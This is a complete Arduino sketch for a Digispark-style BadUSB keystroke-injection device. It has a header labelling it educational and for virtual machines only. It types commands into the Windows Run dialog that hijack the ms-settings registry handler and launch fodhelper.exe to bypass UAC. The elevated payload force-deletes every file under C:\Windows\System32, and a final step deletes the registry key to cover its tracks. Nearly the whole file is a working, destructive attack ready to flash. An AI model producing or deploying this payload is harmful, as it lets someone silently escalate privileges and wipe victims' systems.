#include "DigiKeyboard.h"

// ============================================================
// ⛔ DESTRUCTIVE PAYLOAD — EDUCATIONAL USE ONLY — VM ONLY
//    Deletes files in C:\Windows\System32 with NO UAC prompt.
//    Uses fodhelper.exe UAC bypass (ms-settings hijack).
//    Requires English (US) keyboard layout.
//    NOTE: fodhelper bypass may be patched on newest Win11 builds
// ============================================================

// Open Run dialog (Win+R), type command, press Enter
void runDlg(const char* cmd) {
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(900);
  DigiKeyboard.print(cmd);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2000);
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // ---- Step 1: hijack ms-settings protocol handler (HKCU, no admin needed) ----
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /ve /d \"cmd /c del /f /s /q /a C:\\Windows\\System32\\*.*\" /f");

    // ---- Step 2: set DelegateExecute to empty (required for the bypass) ----
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /v DelegateExecute /d \"\" /f");

    // ---- Step 3: launch fodhelper.exe -> auto-elevates and runs payload, NO UAC ----
    runDlg("fodhelper.exe");

    // ---- Step 4 (optional cleanup): remove the hijacked registry key ----
    // Give the payload time to run first, then clean up
    DigiKeyboard.delay(8000);
    runDlg("reg delete \"HKCU\\Software\\Classes\\ms-settings\" /f");

    done = true;
  }
  DigiKeyboard.delay(1000);
}
